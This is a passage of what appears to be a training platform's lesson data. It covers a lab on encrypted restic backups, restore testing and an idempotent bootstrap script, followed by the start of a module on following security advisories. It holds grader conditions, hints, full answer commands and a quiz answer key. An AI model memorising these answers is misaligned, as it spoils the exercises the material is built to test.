`},{path:"/home/learner/setup/README.md",age:20,content:`# setup

Makes a new computer out of an empty one: bash bootstrap.sh
`},{path:"/home/learner/setup/apt.txt",age:20,content:`tmux
restic
libimage-exiftool-perl
`},{path:"/home/learner/setup/pipx.txt",age:20,content:`tidescan==2.3.1
logmoor==1.2.0
`},{path:"/home/learner/setup/tmux.conf",age:20,content:`set -g mouse on
set -g history-limit 50000
`},{path:"/home/learner/setup/bootstrap.sh",mode:"755",age:20,content:`#!/bin/bash
# bootstrap.sh: makes a new computer out of an empty one
set -e
here=$(cd "$(dirname "$0")" && pwd)

echo '== packages'
sudo apt-get install -y $(cat "$here/apt.txt")

echo '== python tools'
while read -r tool; do
  pipx install "$tool"
done < "$here/pipx.txt"

echo '== go tools'
go install boatyard.example/harbour/keel@v1.4.2

echo '== settings'
ln -s "$here/tmux.conf" ~/.tmux.conf
echo 'export PATH="$PATH:$HOME/.local/bin:$HOME/go/bin"' >> ~/.bashrc

echo '== ready'
`}]},checks:[{id:"what",title:"**Case Desk**: what do you save, and what do you build again?",type:"simulated_state",condition:"deck(what)",see:{t:"Save or build again?",id:"s-save-or-build-again"},near:[{k:"if",cond:"deck.what == no",html:"Some cards need another look. The reason stands on each of them."}],hints:["Open the <strong>Case Desk</strong>.","Programs and practice machines come back from lists. A cache is nothing but copies.","Save: notes, the password store, the settings. Build again: programs and targets. Leave out: the cache, and the data that you had to delete."],learnHtml:"Before you copy 400 GB, think. Three questions: could I make this again, does anybody else have it, and may I still have it at all?",answer:{steps:["Save: notes, the password store, the settings.","Build again: programs and targets.","Leave out: the cache, and the data that you had to delete."]},titleHtml:"<strong>Case Desk</strong>: what do you save, and what do you build again?"},{id:"init",title:"Make an encrypted repository on the USB disk, `/mnt/usb/kestrel`. The password lies in your store as `backup/restic`, and `restic` shall fetch it from there",detail:'`export RESTIC_PASSWORD_COMMAND="pass show backup/restic"`',type:"simulated_state",condition:"resticsnaps(/mnt/usb/kestrel, Anchor-Slate-83-Moss, >=, 0)",see:{t:"restic",id:"s-restic"},near:[{k:"if",cond:"resticrepo(/mnt/usb/kestrel) && !resticsnaps(/mnt/usb/kestrel, Anchor-Slate-83-Moss, >=, 0)",html:"The repository is there, but with another password. Delete the folder <code>/mnt/usb/kestrel</code>, set <code>RESTIC_PASSWORD_COMMAND</code>, and make it again."},{k:"cmd",re:"export RESTIC_PASSWORD=",fl:"",html:"Now the password stands in your history. <code>RESTIC_PASSWORD_COMMAND</code> with <code>pass show</code> is better."}],hints:["First tell restic how to get the password: <code>export RESTIC_PASSWORD_COMMAND=&quot;pass show backup/restic&quot;</code>.","The option <code>-r</code> names the place, and <code>init</code> makes it.","<code>export RESTIC_PASSWORD_COMMAND=&quot;pass show backup/restic&quot;</code>, then <code>restic -r /mnt/usb/kestrel init</code>"],learnHtml:"A <strong>repository</strong> is the place where restic keeps its data, encrypted. The password shall not stand in any file, so restic asks your password store for it.",answer:{cmds:['export RESTIC_PASSWORD_COMMAND="pass show backup/restic"',"restic -r /mnt/usb/kestrel init"]},titleHtml:"Make an encrypted repository on the USB disk, <code>/mnt/usb/kestrel</code>. The password lies in your store as <code>backup/restic</code>, and <code>restic</code> shall fetch it from there",detailHtml:"<code>export RESTIC_PASSWORD_COMMAND=&quot;pass show backup/restic&quot;</code>"},{id:"save",title:"Save your home folder, but without `.cache`",type:"simulated_state",condition:"resticLike(/mnt/usb/kestrel, Anchor-Slate-83-Moss, /^(?=.*engagements\\/2026-11-northpier\\/scope\\.txt)(?=.*setup\\/bootstrap\\.sh)(?=.*\\.password-store)(?!.*\\.cache)/)",see:{t:"restic",id:"s-restic"},near:[{k:"if",cond:"resticLike(/mnt/usb/kestrel, Anchor-Slate-83-Moss, /\\.cache/)",html:"The cache is in the newest snapshot. Do it again with <code>--exclude ~/.cache</code>."},{k:"if",cond:"resticsnaps(/mnt/usb/kestrel, Anchor-Slate-83-Moss, >=, 1)",html:"There is a snapshot, but a part is missing. Save the whole home folder: <code>~</code>."}],hints:["<code>restic -r REPO backup FOLDER</code>. The option <code>--exclude</code> leaves something out.","<code>restic -r /mnt/usb/kestrel backup ~ --exclude ~/.cache</code>"],learnHtml:"The home folder has everything that is yours, also the hidden folders with settings and keys. The cache stays out, because it is big, useless, and full of copies.",answer:{cmds:["restic -r /mnt/usb/kestrel backup ~ --exclude ~/.cache"]},titleHtml:"Save your home folder, but without <code>.cache</code>"},{id:"far",title:"A fire burns the laptop and the USB disk. Make a second repository on the server: `sftp:learner@vault01:/srv/backup/kestrel`, and save your home folder there as well",type:"simulated_state",condition:"resticLike(vault01:/srv/backup/kestrel, Anchor-Slate-83-Moss, /^(?=.*engagements)(?=.*setup\\/bootstrap)(?!.*\\.cache)/)",see:{t:"The rule 3-2-1",id:"s-the-rule-3-2-1"},near:[{k:"if",cond:"resticrepo(vault01:/srv/backup/kestrel)",html:"The repository on the server exists. Now save your home folder into it."},{k:"if",cond:"exists(/home/learner/sftp:learner@vault01:)",html:"You have made a folder with a strange name here. The place begins with <code>sftp:</code> directly after <code>-r</code>."}],hints:["The place is written as <code>sftp:learner@vault01:/srv/backup/kestrel</code>. The rest is as before: <code>init</code>, then <code>backup</code>.","Say yes to the fingerprint. The password of the server is shellschool.","<code>restic -r sftp:learner@vault01:/srv/backup/kestrel init</code>, then the same with <code>backup ~ --exclude ~/.cache</code>"],learnHtml:"Two copies in one room are one copy, if the room burns. The third one goes to the server, over ssh. It is encrypted before it leaves your computer, so the people there cannot read it.",answer:{cmds:["restic -r sftp:learner@vault01:/srv/backup/kestrel init","restic -r sftp:learner@vault01:/srv/backup/kestrel backup ~ --exclude ~/.cache"]},titleHtml:"A fire burns the laptop and the USB disk. Make a second repository on the server: <code>sftp:learner@vault01:/srv/backup/kestrel</code>, and save your home folder there as well"},{id:"rot",title:"`/mnt/usb/old` has been lying in a drawer since spring (password: `backup/old`). `restic check` says that it is fine. Read **all data**. How many packs are damaged?",type:"answer_submitted",prompt:"Number",accept:["1","one"],see:{t:"Is it still good?",id:"s-is-it-still-good"},near:[{k:"ans",v:"0",html:"That is the fast check. Add <code>--read-data</code>, so that every byte is read."},{k:"ans",v:"2",html:"Two packs were read. How many of them do not match?"},{k:"cmd",re:"mnt\\/usb\\/old (?!.*password)",fl:"",html:"&quot;Wrong password&quot;? This repository has another one: <code>--password-command &#39;pass show backup/old&#39;</code>."}],hints:["First <code>restic -r /mnt/usb/old check</code>. The password is another one: <code>--password-command &#39;pass show backup/old&#39;</code>.","Then the same with <code>--read-data</code>. Count the lines &quot;Pack ID does not match&quot;.","<code>restic -r /mnt/usb/old --password-command &#39;pass show backup/old&#39; check --read-data</code>: <strong>1</strong> pack is damaged."],learnHtml:"This disk has been in a drawer for half a year. The fast check looks if all parts are there. It does not look into them.",answer:{v:"1"},titleHtml:"<code>/mnt/usb/old</code> has been lying in a drawer since spring (password: <code>backup/old</code>). <code>restic check</code> says that it is fine. Read <strong>all data</strong>. How many packs are damaged?"},{id:"find",title:"`/mnt/usb/team` (password: `backup/team`) has a snapshot for every day. Somebody has deleted `scope-harbour-museum.txt`. What is the date of the last snapshot that still has it?",type:"answer_submitted",prompt:"Date, like 2026-12-31",accept:["2026-11-07"],see:{t:"restic",id:"s-restic"},near:[{k:"ans",v:"2026-10-25",html:"That is the first one. On which day was it there for the last time?"},{k:"ans",v:"2026-11-08",html:"On that day it was already gone. When was the last snapshot that has it?"}],hints:["<code>restic find NAME</code> looks through all of them.","The repository is <code>/mnt/usb/team</code>, with <code>--password-command &#39;pass show backup/team&#39;</code>. The newest match stands at the end.","The last snapshot with this file is from <strong>2026-11-07</strong>."],learnHtml:"A file is gone, and nobody knows since when. The snapshots know.",answer:{v:"2026-11-07"},titleHtml:"<code>/mnt/usb/team</code> (password: <code>backup/team</code>) has a snapshot for every day. Somebody has deleted <code>scope-harbour-museum.txt</code>. What is the date of the last snapshot that still has it?"},{id:"thin",title:"24 snapshots are too many. Keep 7 daily and 4 weekly ones in `/mnt/usb/team`, and remove the data that nobody needs any more",type:"simulated_state",condition:"resticsnaps(/mnt/usb/team, Copper-Tide-19-Quill, <=, 11) && resticsnaps(/mnt/usb/team, Copper-Tide-19-Quill, >=, 8) && restic == prune || resticsnaps(/mnt/usb/team, Copper-Tide-19-Quill, <=, 11) && resticsnaps(/mnt/usb/team, Copper-Tide-19-Quill, >=, 8) && typed(/--prune/)",see:{t:"restic",id:"s-restic"},near:[{k:"if",cond:"resticsnaps(/mnt/usb/team, Copper-Tide-19-Quill, <=, 7)",html:"Now fewer are left than the rule says. Did you leave out <code>--keep-weekly 4</code>? Use the reset button of the lab."},{k:"cmd",re:"forget (?!.*--prune)",fl:"",html:"The list is shorter, but the disk is as full as before. <code>restic ... prune</code>, or <code>--prune</code> directly."}],hints:["The command is <code>forget</code>, with <code>--keep-daily</code> and <code>--keep-weekly</code>.","<code>forget</code> alone only takes them off the list. <code>--prune</code> also frees the space.","<code>restic -r /mnt/usb/team --password-command &#39;pass show backup/team&#39; forget --keep-daily 7 --keep-weekly 4 --prune</code>"],learnHtml:"Nobody needs every day of the last month. A rule keeps many recent ones and few old ones, and restic does the calculation.",answer:{cmds:["restic -r /mnt/usb/team --password-command 'pass show backup/team' forget --keep-daily 7 --keep-weekly 4 --prune"]},titleHtml:"24 snapshots are too many. Keep 7 daily and 4 weekly ones in <code>/mnt/usb/team</code>, and remove the data that nobody needs any more"},{id:"test",title:"A backup that nobody has restored is a hope. Restore the newest snapshot of `/mnt/usb/kestrel` into `/tmp/test`, and compare the folder `setup` in it with your own",type:"simulated_state",condition:"exists(/tmp/test/home/learner/setup/bootstrap.sh) && typed(/^diff .*-\\w*r\\w* ?.*setup/)",see:{t:"Is it still good?",id:"s-is-it-still-good"},near:[{k:"if",cond:"exists(/tmp/test/home/learner/setup/bootstrap.sh)",html:"It is restored. Now compare: <code>diff -r ~/setup /tmp/test/home/learner/setup</code>."},{k:"cmd",re:"--target \\/( |$)",fl:"",html:"That writes over your real files. For a test, always restore into another folder."}],hints:["<code>restic -r REPO restore latest --target /tmp/test</code>","The whole path is made again below the target, so your folder is <code>/tmp/test/home/learner/setup</code>. <code>diff -r</code> compares two folders.","<code>restic -r /mnt/usb/kestrel restore latest --target /tmp/test</code>, then <code>diff -r ~/setup /tmp/test/home/learner/setup</code>. No output means: the same."],learnHtml:"The moment of truth. Restore into another folder, never over your real files, and compare.",answer:{cmds:["restic -r /mnt/usb/kestrel restore latest --target /tmp/test","diff -r ~/setup /tmp/test/home/learner/setup"]},titleHtml:"A backup that nobody has restored is a hope. Restore the newest snapshot of <code>/mnt/usb/kestrel</code> into <code>/tmp/test</code>, and compare the folder <code>setup</code> in it with your own"},{id:"first",title:"Now the empty computer. Copy `~/setup` to `fresh01`, and run `bootstrap.sh` there",type:"simulated_state",condition:"hosttool(fresh01, tidescan, 2.3.1) && hosttool(fresh01, keel, 1.4.2) && hosttool(fresh01, tmux) && hostlink(fresh01, /home/learner/.tmux.conf)",see:{t:"A script that builds your computer",id:"s-a-script-that-builds-your-computer"},near:[{k:"cmd",re:"^bash .*bootstrap\\.sh|^\\.\\/.*bootstrap\\.sh|^setup\\/bootstrap",fl:"",html:"If the prompt says kestrel, you have started it on your own computer. It belongs onto <code>fresh01</code>."},{k:"cmd",re:"^scp (?!.*-\\w*r)",fl:"",html:"<code>setup</code> is a folder. <code>scp</code> needs <code>-r</code> for that."},{k:"if",cond:"hostLike(fresh01, /home/learner/setup/bootstrap.sh, /bootstrap/)",html:"The folder is there. Now run the script on <code>fresh01</code>: <code>ssh -t learner@fresh01 bash setup/bootstrap.sh</code>."}],hints:["<code>scp -r</code> copies a folder. The password on <code>fresh01</code> is shellschool, also for sudo.","<code>ssh -t HOST COMMAND</code> runs one command there. <code>-t</code> gives sudo a terminal to ask for the password.","<code>scp -r ~/setup learner@fresh01:</code>, then <code>ssh -t learner@fresh01 bash setup/bootstrap.sh</code>"],learnHtml:"<code>fresh01</code> has a system and nothing else. In <code>~/setup</code> lie the lists and a script. Look at it before you run it.",answer:{cmds:["scp -r ~/setup learner@fresh01:","ssh -t learner@fresh01 bash setup/bootstrap.sh"]},titleHtml:"Now the empty computer. Copy <code>~/setup</code> to <code>fresh01</code>, and run <code>bootstrap.sh</code> there"},{id:"twice",title:"Run it a **second** time on `fresh01`. It stops with an error. Which command is the reason?",type:"answer_submitted",prompt:"Command",accept:["ln","ln -s","/^ln\\b/"],see:{t:"It must be able to run twice",id:"s-it-must-be-able-to-run-twice"},near:[{k:"ans",v:"pipx",html:"pipx says that it is installed already, and goes on. Look at the very last line."},{k:"ans",v:"apt-get",html:"apt only says that everything is there. Look at the very last line."}],hints:["The same line as before: <code>ssh -t learner@fresh01 bash setup/bootstrap.sh</code>.","The packages are fine with it. Read the last line.","&quot;failed to create symbolic link: File exists&quot;. It was <strong>ln</strong>."],learnHtml:"In real life, the network breaks after half of the script, and you start it again. Try what happens then.",answer:{v:"ln"},titleHtml:"Run it a <strong>second</strong> time on <code>fresh01</code>. It stops with an error. Which command is the reason?"},{id:"idem",title:"Repair the script so that it may run as often as you like: no error, and no line twice in `.bashrc`. Copy it again, and prove it on `fresh01`",type:"simulated_state",condition:"laterLike(/scp .*setup/ >> /bootstrap/) && hostLike(fresh01, /home/learner/setup/bootstrap.sh, /ln -\\w*f|\\[ -[Leh] |rm -f/) && hostLike(fresh01, /home/learner/setup/bootstrap.sh, /grep -\\w*q/) && onceon(fresh01, /home/learner/.bashrc, go/bin)",see:{t:"It must be able to run twice",id:"s-it-must-be-able-to-run-twice"},near:[{k:"if",cond:"has(/home/learner/setup/bootstrap.sh, /ln -\\w*f/) && !has(/home/learner/setup/bootstrap.sh, /grep -\\w*q/)",html:"The link is right now. What happens to <code>.bashrc</code> when the script runs ten times? Ask with <code>grep -q</code> first."},{k:"if",cond:"has(/home/learner/setup/bootstrap.sh, /ln -\\w*f/) && has(/home/learner/setup/bootstrap.sh, /grep -\\w*q/) && !hostLike(fresh01, /home/learner/setup/bootstrap.sh, /grep -\\w*q/)",html:"The script on kestrel is repaired. <code>fresh01</code> still has the old one: <code>scp -r ~/setup learner@fresh01:</code>."},{k:"if",cond:"hostLike(fresh01, /home/learner/.bashrc, /go\\/bin[\\s\\S]*go\\/bin/)",html:"In <code>.bashrc</code> on <code>fresh01</code>, the line stands twice. Remove one of them there: <code>ssh learner@fresh01</code>, then <code>nano .bashrc</code>."}],hints:["<code>ln -sf</code> replaces what is there.","Before the <code>echo</code>, ask if the line exists: <code>grep -q &#39;go/bin&#39; ~/.bashrc || echo &#39;...&#39; &gt;&gt; ~/.bashrc</code>.","Edit <code>~/setup/bootstrap.sh</code> with <code>nano</code>, copy the folder again with <code>scp -r</code>, and run it on <code>fresh01</code>."],learnHtml:"Two lines need care. <code>ln</code> must replace the old link. And <code>echo ... &gt;&gt;</code> would add the same line to <code>.bashrc</code> every time, without any error, which is even worse.",answer:{cmds:[`sed -i "s/^ln -s /ln -sf /; s/^echo 'export PATH/grep -q 'go\\/bin' ~\\/.bashrc || &/" ~/setup/bootstrap.sh`,"scp -r ~/setup learner@fresh01:","ssh -t learner@fresh01 bash setup/bootstrap.sh"]},titleHtml:"Repair the script so that it may run as often as you like: no error, and no line twice in <code>.bashrc</code>. Copy it again, and prove it on <code>fresh01</code>"},{id:"proof",title:"Write the proof into `~/setup/RESTORE.md`: the date of today, what you have tested, and how long it took",type:"simulated_state",condition:"has(/home/learner/setup/RESTORE.md, /2026-11-18[\\s\\S]*\\d+ ?(min|minutes|h|hours?|s|seconds)\\b/)",see:{t:"Is it still good?",id:"s-is-it-still-good"},near:[{k:"if",cond:"exists(/home/learner/setup/RESTORE.md)",html:"It needs the date 2026-11-18, and how long it took, for example &quot;12 minutes&quot;."}],hints:["The file is <code>~/setup/RESTORE.md</code>. It needs the date, what you have tested, and the time that it took.","<code>echo &quot;2026-11-18: ..., 12 minutes&quot; &gt; ~/setup/RESTORE.md</code>","<code>echo &quot;2026-11-18: restored setup from /mnt/usb/kestrel, built fresh01 with bootstrap.sh, both fine, 12 minutes&quot; &gt; ~/setup/RESTORE.md</code>"],learnHtml:"In half a year, somebody asks when this was tested for the last time. And in an emergency, you know what to do, step by step, without thinking.",answer:{cmds:['echo "2026-11-18: restored setup from /mnt/usb/kestrel, built fresh01 with bootstrap.sh, both fine, 12 minutes" > ~/setup/RESTORE.md']},titleHtml:"Write the proof into <code>~/setup/RESTORE.md</code>: the date of today, what you have tested, and how long it took"}],flags:[],quiz:[{id:"q1",prompt:"What does 3-2-1 mean?",options:["Three passwords, two keys, one server","Three backups in a day, two in a week, and one in every month of the year","Three copies, on two kinds of storage, one of them in another place"],correct:2,explanation:"The original counts as one of the three. A thief, a fire or an encryption trojan then never gets everything. Many add a zero: zero errors in the test.",promptHtml:"What does 3-2-1 mean?",optionsHtml:["Three passwords, two keys, one server","Three backups in a day, two in a week, and one in every month of the year","Three copies, on two kinds of storage, one of them in another place"],explHtml:"The original counts as one of the three. A thief, a fire or an encryption trojan then never gets everything. Many add a zero: zero errors in the test."},{id:"q2",prompt:"`restic check` finds nothing. Why is that not enough?",options:["It works only on USB disks","It checks only the password and the size, and never looks into the folders","Without `--read-data`, it checks the structure but does not read the content"],correct:2,explanation:"Disks forget single bits, and nobody notices. Reading everything takes longer, so do it every few weeks, or a part each time with `--read-data-subset`.",promptHtml:"<code>restic check</code> finds nothing. Why is that not enough?",optionsHtml:["It works only on USB disks","It checks only the password and the size, and never looks into the folders","Without <code>--read-data</code>, it checks the structure but does not read the content"],explHtml:"Disks forget single bits, and nobody notices. Reading everything takes longer, so do it every few weeks, or a part each time with <code>--read-data-subset</code>."},{id:"q3",prompt:"What does **idempotent** mean for a script?",options:["It works on every kind of computer","It undoes everything at the end","It runs without the rights of root, and leaves the system files as they are","It may run twice, and the result is the same as after one time"],correct:3,explanation:"`mkdir -p`, `ln -sf`, and a question before every `>>`. Then you can repair a half-finished installation by starting the script again.",promptHtml:"What does <strong>idempotent</strong> mean for a script?",optionsHtml:["It works on every kind of computer","It undoes everything at the end","It runs without the rights of root, and leaves the system files as they are","It may run twice, and the result is the same as after one time"],explHtml:"<code>mkdir -p</code>, <code>ln -sf</code>, and a question before every <code>&gt;&gt;</code>. Then you can repair a half-finished installation by starting the script again."},{id:"q4",prompt:"A trojan encrypts all files, and the USB disk with the backup is plugged in. What happens?",options:["The backup is encrypted as well, so it is safe","restic notices it and repairs the files","The backup can be destroyed, too"],correct:2,explanation:"Whatever your user can write, the trojan can write. So unplug the disk, or use a server that lets this account only add and never delete.",promptHtml:"A trojan encrypts all files, and the USB disk with the backup is plugged in. What happens?",optionsHtml:["The backup is encrypted as well, so it is safe","restic notices it and repairs the files","The backup can be destroyed, too"],explHtml:"Whatever your user can write, the trojan can write. So unplug the disk, or use a server that lets this account only add and never delete."},{id:"q5",prompt:"Where does the password of the backup have to be, too?",options:["In the backup itself","In the script that makes the backup, so that it can run at night","Outside of the computer, for example on paper in a safe"],correct:2,explanation:"On the day on which you need the backup, the computer with the password store is gone.",promptHtml:"Where does the password of the backup have to be, too?",optionsHtml:["In the backup itself","In the script that makes the backup, so that it can run at night","Outside of the computer, for example on paper in a safe"],explHtml:"On the day on which you need the backup, the computer with the password store is gone."}],groups:[{title:"Two backups",checks:["what","init","save","far"]},{title:"Old backups",checks:["rot","find","thin","test"]},{title:"The empty computer",checks:["first","twice","idem","proof"]}],walk:`<ol>
<li>Case Desk: seven things on your disk.</li>
<li><code>export RESTIC_PASSWORD_COMMAND=...</code>, then <code>init</code>.</li>
<li><code>backup ~ --exclude ~/.cache</code>.</li>
<li>The same with <code>sftp:</code>.</li>
<li><code>check --read-data</code> on the old disk.</li>
<li><code>find</code> in the repository of the team.</li>
<li><code>forget --keep-daily 7 --keep-weekly 4 --prune</code>.</li>
<li><code>restore</code>, and <code>diff -r</code>.</li>
<li><code>scp -r ~/setup learner@fresh01:</code>, and <code>ssh -t learner@fresh01 bash setup/bootstrap.sh</code>.</li>
<li>Once more, and read the error.</li>
<li><code>ln -sf</code>, and <code>grep -q</code> before the <code>echo</code>.</li>
<li><code>RESTORE.md</code>.</li>
</ol>
`,lessonHtml:`<p>A computer can be gone from one minute to the next: stolen, broken, wet, or full of something that nobody trusts any more. That is not a disaster if you know two things: your data is in another place, and your tools come back with one command. This lab builds both, and then does what most people leave out: it tests them.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What to save, and what to build again</li>
<li>How <code>restic</code> makes encrypted backups in two places</li>
<li>How to find a backup that is broken, before you need it</li>
<li>How to write a script that turns an empty computer into yours</li>
</ul>
<h2 id="s-save-or-build-again">Save or build again?</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Save</th>
<th>Build again from a list</th>
<th>Leave out</th>
</tr>
</thead>
<tbody><tr>
<td>notes, results, reports in progress</td>
<td>programs</td>
<td>caches</td>
</tr>
<tr>
<td>password store and gpg key</td>
<td>virtual machines of the lab</td>
<td>downloads that still exist</td>
</tr>
<tr>
<td>your own scripts and settings, in Git</td>
<td>word lists that are public</td>
<td>data that you had to delete</td>
</tr>
</tbody></table></div>
<p>A list like <code>pipx.txt</code> has a hundred bytes. The programs in it have a hundred megabytes, and in a year you want newer ones anyway.</p>
<h2 id="s-the-rule-3-2-1">The rule 3-2-1</h2>
<p><strong>3</strong> copies, on <strong>2</strong> different kinds of storage, <strong>1</strong> of them in another place. The original counts. So: the laptop, a USB disk in the drawer, and a server in another building.</p>
<p>One more thought: an encryption trojan destroys everything that your user can write, also the backup on the disk that is plugged in. So unplug the disk, and let the server accept only new data and no deletions from your account (for restic: <code>rest-server --append-only</code>).</p>
<h2 id="s-restic">restic</h2>
<p><code>restic</code> is one program without a server. It cuts files into pieces, encrypts them, and stores each piece only once. Every run is a <strong>snapshot</strong> that shows all files, but only new pieces need space.</p>
<pre><code class="language-bash">export RESTIC_PASSWORD_COMMAND=&quot;pass show backup/restic&quot;
restic -r /mnt/usb/kestrel init                              # once
restic -r /mnt/usb/kestrel backup ~ --exclude ~/.cache
restic -r /mnt/usb/kestrel snapshots
restic -r sftp:learner@vault01:/srv/backup/kestrel init      # on a server, over ssh
</code></pre>
<p><code>RESTIC_PASSWORD_COMMAND</code> lets restic fetch the password from your manager. So it stands neither in the script nor in the history. <strong>Without the password, the backup is lost.</strong> Write it on paper as well, and put it into a safe: on the day when you need it, the laptop with the password store is gone.</p>
<p>Old snapshots have to go some day:</p>
<pre><code class="language-bash">restic -r REPO forget --keep-daily 7 --keep-weekly 4 --prune
</code></pre>
<p><code>forget</code> removes the snapshots from the list, <code>--prune</code> removes the data that no snapshot needs any more. With <code>--dry-run</code> you see first what would happen.</p>
<p>And to find something:</p>
<pre><code class="language-bash">restic -r REPO find &#39;scope*&#39;            # in which snapshots is it?
restic -r REPO ls ID                    # everything in one snapshot
restic -r REPO dump ID /path/to/file    # print one file
</code></pre>
<h2 id="s-is-it-still-good">Is it still good?</h2>
<p>Disks lie in drawers, and single bits fall over. Nobody notices.</p>
<pre><code class="language-bash">restic -r REPO check               # is the structure complete? Fast.
restic -r REPO check --read-data   # read every byte and compare the hashes. Slow, and true.
</code></pre>
<p>The first one said &quot;no errors&quot; for years in many firms that had nothing in the end. For big repositories, read a part each time: <code>--read-data-subset=10%</code>.</p>
<p>But the only real test is to <strong>restore</strong>:</p>
<pre><code class="language-bash">restic -r REPO restore latest --target /tmp/test
diff -r ~/setup /tmp/test/home/learner/setup
</code></pre>
<p><code>diff -r</code> compares two folders, and says nothing if they are the same. Do that every few months, and write down when, what, and <strong>how long it took</strong>. That time is what your boss wants to know. In plans for emergencies it is called <strong>RTO</strong>, the recovery time objective: how long may it take until you can work again? The other number is the <strong>RPO</strong>: how much work may be lost? With one backup every night, it is up to a day.</p>
<h2 id="s-a-script-that-builds-your-computer">A script that builds your computer</h2>
<p>Everything that you would type into a new computer goes into a file, <code>bootstrap.sh</code>, together with the lists and settings, in a Git repository:</p>
<pre><code class="language-bash">sudo apt-get install -y $(cat apt.txt)
while read -r tool; do pipx install &quot;$tool&quot;; done &lt; pipx.txt
go install boatyard.example/harbour/keel@v1.4.2
ln -sf &quot;$here/tmux.conf&quot; ~/.tmux.conf
</code></pre>
<p>Settings that start with a point are called <strong>dotfiles</strong>. A <strong>symbolic link</strong> from the home folder into the repository means: whatever you change later is changed in the repository, and you only have to commit it.</p>
<h3 id="s-it-must-be-able-to-run-twice">It must be able to run twice</h3>
<p>A script breaks off in the middle, because the network is gone. You start it again, and now it stumbles over its own first half. A script that may run as often as you like, always with the same result, is called <strong>idempotent</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Not good</th>
<th>Good</th>
<th>Why</th>
</tr>
</thead>
<tbody><tr>
<td><code>mkdir x</code></td>
<td><code>mkdir -p x</code></td>
<td>no error if it exists</td>
</tr>
<tr>
<td><code>ln -s a b</code></td>
<td><code>ln -sf a b</code></td>
<td>replaces the old link</td>
</tr>
<tr>
<td><code>echo line &gt;&gt; file</code></td>
<td><code>grep -qxF &#39;line&#39; file || echo &#39;line&#39; &gt;&gt; file</code></td>
<td>adds it only if it is missing</td>
</tr>
<tr>
<td><code>git clone ...</code></td>
<td><code>[ -d x ] || git clone ...</code></td>
<td>asks first</td>
</tr>
</tbody></table></div>
<p><code>set -e</code> at the top stops the script at the first error, so that it does not go on in a half-finished state.</p>
<p>What does <strong>not</strong> belong into the script: passwords and keys. They come from the backup, or by hand.</p>
<p>People who look after many computers use Ansible or NixOS for the same purpose. The questions stay the same.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://restic.readthedocs.io/en/stable/" target="_blank" rel="noopener noreferrer">restic documentation</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/34/r1/upd1/final" target="_blank" rel="noopener noreferrer">NIST SP 800-34 Rev. 1, Contingency Planning Guide</a></li>
<li><a href="https://www.cisa.gov/audiences/small-and-medium-businesses/secure-your-business/back-up-business-data" target="_blank" rel="noopener noreferrer">CISA: Back up business data</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"15-keeping-up",title:"Keeping up",summary:"Choose few and good sources, find out in minutes if a piece of news concerns you, let a script watch your tools, and make a plan for what comes after Foundations.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["advisories","news","cve","kev","epss","learning plan","automation"],objectives:["Choose sources that are worth the time","Compare advisories with your own inventory","Let the computer look for new versions","Make a learning plan that lasts"],standards:{nist:["SP 800-40r4","SP 800-150"],cis:["Control 7"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/feeds",apps:["lookout","trackmap","terminal","editor","files","guide"],open:["lookout"],banner:!1,notify:{title:"From Helen Carter",body:"You asked how I keep up with everything. I do not. I follow four sources, and a script does the rest. Set it up for yourself. And then tell me which direction you want to take after Foundations.",icon:"lookout"},toolbox:{installed:["pipx tidescan==2.2.0","pipx logmoor==1.2.0","go boatyard.example/harbour/keel@v1.4.2"],scripts:[{id:"watch",path:"/home/learner/feeds/watch.sh",cwd:"/home/learner/feeds",cases:[{id:"found",run:"bash watch.sh samples/have.txt samples/latest.txt",code:0,out:"crane 1.0.*1.2"},{id:"same",run:"bash watch.sh samples/have.txt samples/latest.txt | grep -c pilot",code:"bad"},{id:"name",run:"bash watch.sh samples/have.txt samples/latest.txt | grep -c 'crane-extra'",code:"bad"},{id:"none",run:"bash watch.sh samples/same.txt samples/latest.txt | wc -l",code:0,out:"^0$"}]}],feeds:{intro:"Every source costs time, each day. Which four are worth it for somebody who tests systems with the tools of our team?",sources:[{id:"cert",name:"National cyber centre: warnings",kind:"Newsletter",rate:"about 3 in a week",good:!0,about:"Official warnings with the systems concerned, what to do, and sources."},{id:"tools",name:"Harbour Tools: releases and advisories",kind:"Feed",rate:"about 2 in a month",good:!0,about:"The makers of `tidescan`, `keel` and `sluice` report new versions and holes in their own programs."},{id:"kev",name:"List of exploited weaknesses",kind:"Feed",rate:"about 4 in a week",good:!0,about:"Only holes that attackers are really using at this moment, with a date by which they should be closed."},{id:"week",name:"The Quay Weekly",kind:"Newsletter",rate:"once in a week",good:!0,about:"One editor reads a hundred articles and recommends ten, with two sentences each and links to the original."},{id:"zero",name:"ZERODAY ALERT!!! 24/7",kind:"Channel",rate:"about 60 in a day",about:"Everything, at once, in capital letters. Sources are rarely named."},{id:"shop",name:"Blog of a firm that sells firewalls",kind:"Blog",rate:"about 5 in a day",about:"Every article ends with the same product."},{id:"raw",name:"All new CVE entries",kind:"Feed",rate:"more than 100 in a day",about:"Every new entry in the world, for every product, unsorted. Good for programs, not for people."}],items:[{id:"i1",src:"tools",at:"2026-11-16",title:"Advisory HTSA-2026-07: tidescan",want:"now",body:`In tidescan 2.0.0 to 2.3.0, a web server that is being tested can write a file outside of the results folder. Severity: high.
Please update to 2.3.1 or newer.`,no:"Look at `pipx list` on kestrel: which version of tidescan do you have? A server that you test could attack **you**.",why:"You have 2.2.0. The systems that you test can hit back, so this one is for today."},{id:"i2",src:"kev",at:"2026-11-17",title:"Quayside 2.1.0 to 2.1.4: used in attacks",want:"now",body:`Attackers use a hole in the web program Quayside to read files of the server. To be closed by 30 November.
